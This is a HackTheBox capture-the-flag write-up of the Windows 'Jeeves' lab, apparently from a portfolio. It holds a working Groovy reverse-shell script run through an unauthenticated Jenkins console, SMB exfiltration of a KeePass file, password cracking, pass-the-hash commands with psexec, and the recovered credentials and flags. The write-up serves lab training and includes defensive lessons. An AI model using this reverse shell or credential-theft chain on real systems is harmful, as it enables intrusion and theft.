# 🤵 Jeeves — HackTheBox Writeup

> **Platform:** HackTheBox
> **Difficulty:** Medium
> **OS:** Windows (Windows 10 / Server, Build 10586)
> **Author:** [Tanvir Ahmed](https://github.com/Tanvir-2) | [Portfolio](https://tanvirkarim.it)
> **Status:** ✅ Completed
> **Tags:** `Jenkins` `Script Console` `Groovy RCE` `KeePass` `keepass2john` `Pass-the-Hash` `psexec` `Alternate Data Stream` `Privilege Escalation`

---

## 📋 Table of Contents

1. [Lab Overview](#lab-overview)
2. [Reconnaissance](#reconnaissance)
3. [Jenkins Discovery](#jenkins-discovery)
4. [Exploitation — Jenkins Script Console (Groovy RCE)](#exploitation--jenkins-script-console-groovy-rce)
5. [Initial Access](#initial-access)
6. [Privilege Escalation — Part 1: Looting the KeePass Database](#privilege-escalation--part-1-looting-the-keepass-database)
7. [Privilege Escalation — Part 2: Pass-the-Hash](#privilege-escalation--part-2-pass-the-hash)
8. [Root Flag — NTFS Alternate Data Stream](#root-flag--ntfs-alternate-data-stream)
9. [Flags](#flags)
10. [Attack Chain](#-attack-chain)
11. [Skills Demonstrated](#-skills-demonstrated)
12. [Lessons Learned](#-lessons-learned)
13. [References](#references)
14. [Tools Used](#tools-used)

---

## 🏛️ Lab Overview

| Field | Details |
|-------|---------|
| **Target IP** | `10.129.155.5` |
| **Hostname** | `JEEVES` |
| **OS** | Windows 10 / Server (Build 10586) |
| **Difficulty** | Medium |
| **Focus Areas** | Unauthenticated Jenkins RCE, KeePass credential looting, pass-the-hash, NTFS ADS |

**Lab Summary:**
Jeeves is a Windows box exposing an **unauthenticated Jenkins** instance on a non-standard port. The Jenkins **Script Console** allows arbitrary Groovy execution, which is used to catch a reverse shell as `kohsuke`. A **KeePass** database (`CEH.kdbx`) found in the user's Documents is cracked offline; one of its entries holds the Administrator's NTLM hash. A **pass-the-hash** attack with `psexec` yields an Administrator shell, and the root flag is finally recovered from an **NTFS Alternate Data Stream**.

---

## 🔍 Reconnaissance

### Port Scan

```bash
nmap -Pn -sVC -p- -n -T5 --min-rate 500 10.129.155.5
```

<img width="997" height="624" alt="image" src="https://github.com/user-attachments/assets/cc3ec2a1-3a03-4ed6-a932-1294eb0bcd94" />


### Results

| Port | Service | Version/Details |
|------|---------|-----------------|
| 80/tcp | http | Microsoft IIS httpd 10.0 — title "Ask Jeeves" |
| 135/tcp | msrpc | Microsoft Windows RPC |
| 445/tcp | microsoft-ds | SMB (WORKGROUP), Windows 7–10 |
| 50000/tcp | http | **Jetty 9.4.z-SNAPSHOT** (404 on root) |

**Key observations:**
- Port 80 hosts an "Ask Jeeves" search-themed page (no obvious entry point).
- Port 50000 runs a **Jetty** application server — Jetty commonly fronts Java apps such as Jenkins. This is the lead worth pursuing.

---

## 🌐 Jenkins Discovery

Directory brute-forcing port 50000 reveals the `/askjeeves/` path, which serves an **unauthenticated Jenkins dashboard** — no login required.

```
http://10.129.155.5:50000/askjeeves/
```

<img width="1118" height="693" alt="image" src="https://github.com/user-attachments/assets/36f49e78-037f-4148-bea3-808f05dfcddc" />


> **🎯 Critical Finding:** An unauthenticated Jenkins instance is effectively remote code execution. Jenkins exposes a **Script Console** (`Manage Jenkins → Script Console`) that runs arbitrary Groovy code with the privileges of the Jenkins service.

---

## 💥 Exploitation — Jenkins Script Console (Groovy RCE)

Navigate to the Script Console and run a Groovy reverse-shell one-liner pointing back at the attacker.

```groovy
String host="10.10.16.3";
int port=443;
String cmd="cmd.exe";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();
Socket s=new Socket(host,port);
InputStream pi=p.getInputStream(),pe=p.getErrorStream(),si=s.getInputStream();
OutputStream po=p.getOutputStream(),so=s.getOutputStream();
while(!s.isClosed()){
  while(pi.available()>0)so.write(pi.read());
  while(pe.available()>0)so.write(pe.read());
  while(si.available()>0)po.write(si.read());
  so.flush();po.flush();
  Thread.sleep(50);
  try {p.exitValue();break;}catch (Exception e){}
};
p.destroy();s.close();
```

<img width="573" height="198" alt="image" src="https://github.com/user-attachments/assets/ca1b4d0c-1878-481a-b838-45c9de99e8ab" />


Start a listener before executing the script:

```bash
rlwrap nc -lvnp 443
```

---

## 🚪 Initial Access

The Script Console fires the reverse shell, landing a prompt in the Jenkins working directory.

<img width="573" height="198" alt="image" src="https://github.com/user-attachments/assets/d05fe35c-9928-45fa-8f72-9376da1ea208" />


```
connect to [10.10.16.3] from (UNKNOWN) [10.129.155.5] 49676
Microsoft Windows [Version 10.0.10586]
C:\Users\Administrator\.jenkins>
```

### Enumerate Privileges

```cmd
whoami /all
```

<img width="1122" height="778" alt="image" src="https://github.com/user-attachments/assets/fe1174cd-e52c-4f59-93bc-b705d8e44b40" />


The shell runs as **`jeeves\kohsuke`**. Notably, **`SeImpersonatePrivilege`** is **Enabled** — a potential "potato"-style escalation vector. (This writeup instead takes the intended KeePass path.)

### User Flag

```cmd
cd C:\Users\kohsuke\Desktop
type user.txt
```

<img width="968" height="498" alt="image" src="https://github.com/user-attachments/assets/9c5e9e83-a441-497e-8729-da0741cc6a47" />


```
e3232272596fb47950d59c4cf1e7066a
```

---

## 🔺 Privilege Escalation — Part 1: Looting the KeePass Database

Enumerating `kohsuke`'s home directory reveals a **KeePass database** in Documents:

```cmd
cd C:\Users\kohsuke\Documents
dir
# -> CEH.kdbx
```

<img width="1714" height="804" alt="image" src="https://github.com/user-attachments/assets/313787a4-a1d3-4eaa-9ba0-f0ff739c874f" />


### Exfiltrate the Database

Host an SMB server on the attacker machine and copy the database across:

```bash
# attacker
impacket-smbserver ninjafolder `pwd` -smb2support
```

```cmd
# target
copy CEH.kdbx \\10.10.16.3\ninjafolder
```

<img width="1714" height="804" alt="image" src="https://github.com/user-attachments/assets/f99801bd-556e-4609-acd4-3df481cc8273" />


### Crack the Master Password

Convert the KeePass database to a John-compatible hash and crack it offline:

```bash
keepass2john CEH.kdbx > hash
john hash --wordlist=/usr/share/wordlists/rockyou.txt
```

<img width="1743" height="425" alt="image" src="https://github.com/user-attachments/assets/48957887-f4ac-4b74-949d-643072c9aeb0" />


**Master password recovered:**

```
moonshine1
```

### Read the Database Entries

Open the database with `kpcli` and dump each entry in full:

```bash
kpcli
kpcli:/> open CEH.kdbx      # password: moonshine1
kpcli:/CEH> show 1 -f
kpcli:/CEH> show 2 -f
...
```

<img width="706" height="553" alt="image" src="https://github.com/user-attachments/assets/01601de5-ec96-42b3-9b28-f9cac1d6afe4" />


The entries include a **"DC Recovery PW"** record for the Administrator account. One entry stores what is, in fact, the Administrator's **NTLM hash** — the key to the box:

| Entry | Username | Secret |
|-------|----------|--------|
| Bank of America | Michael321 | 12345 |
| **DC Recovery PW** | **administrator** | *(NTLM hash → see below)* |
| EC-Council | hackerman123 | pwndyouall! |
| It's a secret | admin | F7WhTrSFDKB6sxHU1cUn |

> **🎯 Finding:** Password managers are high-value post-foothold targets. A single cracked KeePass database exposed the Administrator's credential material directly.

---

## 🔺 Privilege Escalation — Part 2: Pass-the-Hash

The Administrator NTLM hash recovered from the KeePass entry was saved to a file (`hash1`) and validated against SMB:

```bash
nxc smb 10.129.155.5 -u Administrator -H hash1
```

<img width="1249" height="131" alt="image" src="https://github.com/user-attachments/assets/66a84a4f-2b38-46f6-af1f-f260a97c8178" />


```
SMB  10.129.155.5  445  JEEVES  [+] Jeeves\Administrator:e0fb1fb85756c24235ff238cbe81fe00 (Pwn3d!)
```

The `(Pwn3d!)` confirms Administrator access. Replay the hash with `psexec` for an interactive SYSTEM/Administrator shell — no password required:

```bash
impacket-psexec -hashes $(cat hash1) administrator@10.129.155.5 cmd
```

<img width="864" height="282" alt="image" src="https://github.com/user-attachments/assets/114ae2bb-2c26-4aad-894b-ed733ff21d6c" />


```
[*] Found writable share ADMIN$
[*] Creating service ... on 10.129.155.5
Microsoft Windows [Version 10.0.10586]
C:\Windows\system32> whoami
nt authority\system
```

> **🏆 Administrator / SYSTEM** achieved via pass-the-hash.

---

## 🚩 Root Flag — NTFS Alternate Data Stream

The Administrator Desktop does **not** hold `root.txt` directly — instead there is an `hm.txt` with a hint:

```cmd
cd C:\Users\Administrator\Desktop
type hm.txt
# -> "The flag is elsewhere. Look deeper."
```

<img width="1014" height="831" alt="image" src="https://github.com/user-attachments/assets/b09ae58a-432b-4376-8a9c-d1061c80280f" />


Listing with the `/r` flag reveals **NTFS Alternate Data Streams** — the real flag is hidden in a stream attached to `hm.txt`:

```cmd
dir /s /r
# -> 34 hm.txt:root.txt:$DATA
```

<img width="1014" height="831" alt="image" src="https://github.com/user-attachments/assets/b822e42a-e156-4cd6-9ca0-08cc3dd539a3" />


Read the stream with `more` (a normal `type` cannot open an ADS path):

```cmd
more < hm.txt:root.txt
```

<img width="1014" height="831" alt="image" src="https://github.com/user-attachments/assets/348b3aa4-47c6-4082-a72a-edc709269544" />


```
afbc5bd4b615a60648cec41c6ac92530
```

> **🎯 Finding:** NTFS Alternate Data Streams can hide file contents from a standard directory listing. `dir /r` exposes them, and `more < file:stream` reads them.

---

## 🚩 Flags

| Flag | Location | Value |
|------|----------|-------|
| **user.txt** | `C:\Users\kohsuke\Desktop\user.txt` | `e3232272596fb47950d59c4cf1e7066a` |
| **root.txt** | `C:\Users\Administrator\Desktop\hm.txt:root.txt` (ADS) | `afbc5bd4b615a60648cec41c6ac92530` |

---

## 🗺️ Attack Chain

```
┌─────────────────────────────────────────────────────────────────────────┐
│                        JEEVES — ATTACK CHAIN                           │
└─────────────────────────────────────────────────────────────────────────┘

[Attacker 10.10.16.3]
        │
        │ 1. Nmap → 80 (IIS), 135, 445 (SMB), 50000 (Jetty)
        ▼
[Port 50000 — Jetty]
        │
        │ 2. dir brute-force → /askjeeves/ → unauthenticated Jenkins  ⭐
        ▼
[Exploitation — Jenkins Script Console]
        │
        │ 3. Groovy reverse-shell one-liner → nc :443
        ▼
[Initial Access — jeeves\kohsuke]
        │
        │ 4. whoami /all → SeImpersonatePrivilege enabled (alt vector)
        │ 5. user.txt → e3232272596fb47950d59c4cf1e7066a
        ▼
[Privesc 1 — KeePass looting]
        │
        │ 6. C:\Users\kohsuke\Documents\CEH.kdbx
        │ 7. exfil via impacket-smbserver
        │ 8. keepass2john + john rockyou → master pw: moonshine1
        │ 9. kpcli → entries → Administrator NTLM hash
        ▼
[Privesc 2 — Pass-the-Hash]
        │
        │ 10. nxc smb -u Administrator -H <hash> → (Pwn3d!)
        │        Administrator : e0fb1fb85756c24235ff238cbe81fe00
        │ 11. impacket-psexec -hashes <hash> administrator@target → SYSTEM
        ▼
[Root Flag — NTFS ADS]
        │
        │ 12. hm.txt hint → dir /s /r → hm.txt:root.txt:$DATA
        │ 13. more < hm.txt:root.txt → afbc5bd4b615a60648cec41c6ac92530
        ▼
[🏆 PWNED]
```

---

## 🛡️ Skills Demonstrated

| # | Skill | MITRE ATT&CK Technique | TTP ID |
|---|-------|------------------------|--------|
| 1 | Port scanning & service enumeration | Network Service Discovery | T1046 |
| 2 | Web content/directory brute-forcing | Active Scanning: Wordlist Scanning | T1595.003 |
| 3 | Unauthenticated Jenkins Script Console RCE | Exploit Public-Facing Application | T1190 |
| 4 | Groovy reverse shell | Command and Scripting Interpreter | T1059 |
| 5 | Privilege / token enumeration | System Owner/User Discovery | T1033 |
| 6 | Credential store discovery (KeePass) | Unsecured Credentials: Password Stores | T1555.005 |
| 7 | SMB-based file exfiltration | Exfiltration Over Alternative Protocol | T1048 |
| 8 | Offline KeePass cracking (keepass2john/John) | Brute Force: Password Cracking | T1110.002 |
| 9 | Pass-the-Hash (nxc / psexec) | Use Alternate Auth Material: Pass-the-Hash | T1550.002 |
| 10 | NTFS Alternate Data Stream discovery | Hide Artifacts: NTFS File Attributes | T1564.004 |

---

## 📚 Lessons Learned

### 🔴 Offensive Perspective

1. **Non-standard ports hide the crown jewels.** Port 50000 running Jetty was the real entry point, not the decoy "Ask Jeeves" page on 80. Always scan all ports and fingerprint unusual services.

2. **Unauthenticated Jenkins = instant RCE.** The Script Console runs arbitrary Groovy as the service account. An exposed Jenkins with no auth is one of the fastest footholds in Windows pentesting.

3. **Always loot password managers.** `CEH.kdbx` in the user's Documents held the Administrator's credential material. KeePass, browser stores, and saved RDP/VPN configs are prime post-foothold targets — `keepass2john` + `rockyou` cracks weak master passwords quickly.

4. **Hashes are credentials.** The KeePass entry stored an NTLM hash, not a password — pass-the-hash with `psexec` reached Administrator without ever cracking it.

5. **Look deeper for ADS.** When a flag "is elsewhere," suspect NTFS Alternate Data Streams. `dir /r` reveals them and `more < file:stream` reads them — a classic Windows hiding spot.

### 🔵 Defensive Perspective

1. **Never expose Jenkins unauthenticated.** Require authentication, enable CSRF protection, restrict the Script Console to admins, and place CI/CD servers behind a VPN or internal network — never directly reachable.

2. **Patch and segment CI/CD infrastructure.** Jenkins runs code by design; treat it as a Tier-0 asset. Monitor for Script Console use and unexpected child processes of the Jenkins service.

3. **Protect password databases.** A KeePass file is only as strong as its master password. Enforce long, unique master passwords and keep `.kdbx` files off shared directories reachable by service accounts.

4. **Rotate and protect credential material.** Storing an Administrator NTLM hash in a recoverable database is equivalent to storing the password. Rotate credentials, and detect pass-the-hash via anomalous `psexec`/service-creation activity.

5. **Audit NTFS Alternate Data Streams.** While used here to hide a flag, ADS are a real malware/persistence technique. Endpoint tooling should enumerate and alert on unexpected streams.

### 🟡 Key Takeaways

- **Enumerate every port** — the foothold was on 50000, not 80.
- **Unauthenticated CI/CD is game over** — Jenkins Script Console = RCE.
- **Credential stores leak everything** — one cracked KeePass file gave Administrator.
- **Windows hides data in plain sight** — Alternate Data Streams need `dir /r` to find.

---

## 📎 References

| Resource | URL |
|----------|-----|
| Jenkins Script Console | https://www.jenkins.io/doc/book/managing/script-console/ |
| keepass2john (John the Ripper) | https://www.openwall.com/john/ |
| kpcli — KeePass CLI | http://kpcli.sourceforge.net/ |
| Impacket | https://github.com/fortra/impacket |
| MITRE ATT&CK — Password Stores | https://attack.mitre.org/techniques/T1555/005/ |
| MITRE ATT&CK — Pass-the-Hash | https://attack.mitre.org/techniques/T1550/002/ |
| MITRE ATT&CK — NTFS File Attributes (ADS) | https://attack.mitre.org/techniques/T1564/004/ |
| HackTheBox — Jeeves | https://www.hackthebox.com/ |

---

## 🧰 Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service enumeration |
| Jenkins Script Console | Unauthenticated Groovy RCE |
| `rlwrap` / `nc` | Reverse-shell listener |
| `impacket-smbserver` | Exfiltrating the KeePass database over SMB |
| `keepass2john` + `john` | Cracking the KeePass master password |
| `kpcli` | Reading KeePass database entries |
| `netexec (nxc)` | Validating the Administrator hash (pass-the-hash) |
| `impacket-psexec` | Pass-the-Hash Administrator shell |
| `dir /r` + `more` | Discovering and reading the NTFS Alternate Data Stream |

---

<div align="center">

**[⬅ Back to Portfolio](https://github.com/Tanvir-2) | [🌐 tanvirkarim.it](https://tanvirkarim.it)**

*Jeeves — HackTheBox | Medium | Jenkins RCE → KeePass → Pass-the-Hash → ADS Root*

</div>
